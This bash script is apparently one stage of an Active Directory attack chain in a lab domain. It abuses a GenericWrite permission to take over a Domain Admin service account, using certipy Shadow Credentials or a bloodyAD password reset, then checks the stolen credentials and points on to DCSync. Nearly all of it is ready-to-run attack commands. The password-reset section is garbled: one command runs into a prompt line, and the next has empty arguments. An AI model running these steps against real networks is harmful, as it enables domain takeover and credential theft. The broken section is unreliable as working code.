#!/usr/bin/env bash
# ============================================================================
# Stage 5: ACL Abuse
# Path: helpdesk01 (member of HelpDesk group) --GenericWrite--> svc_backup (DA)
# We use GenericWrite to add a "Shadow Credential" (modern, Impacket/certipy-
# friendly) OR fall back to a direct password reset with bloodyAD.
# ============================================================================
set -euo pipefail

DC_IP="10.10.10.10"
DOMAIN="goadlite.local"
ABUSE_USER="helpdesk01"
read -r -s -p "Enter helpdesk01 password: " ABUSE_PASS; echo
TARGET="svc_backup"

echo "[*] Method A - Shadow Credentials attack (works even without reset rights,"
echo "    only needs GenericWrite/WriteProperty on msDS-KeyCredentialLink)..."
certipy-ad shadow auto \
  -u "${ABUSE_USER}@${DOMAIN}" -p "$ABUSE_PASS" \
  -account "$TARGET" -dc-ip "$DC_IP"
# This returns an NT hash for svc_backup directly - skip to Stage 6/7 with it.

echo ""
echo "[*] Method B - Direct password reset via bloodyAD (simpler GenericWrite abuse)..."
bloodyAD --host "$DC_IP" -d "$DOMAIN" -u "$ABUSE_USER" -p "$ABUSE_PASS" \
  read -r -s -p "Enter new disposable svc_backup password: " NEW_TARGET_PASS; echo
bloodyAD --host "" -d "" -u "" -p "" set password "" ""

echo "[*] Verifying new credentials work..."
nxc smb "$DC_IP" -u "$TARGET" -p "$NEW_TARGET_PASS"

# Either method gets you authenticated as svc_backup, which is a Domain Admin
# in this lab. Proceed to Stage 6 (lateral movement, optional) or straight to
# Stage 7 (DCSync) since you already hold Domain Admin equivalent rights.
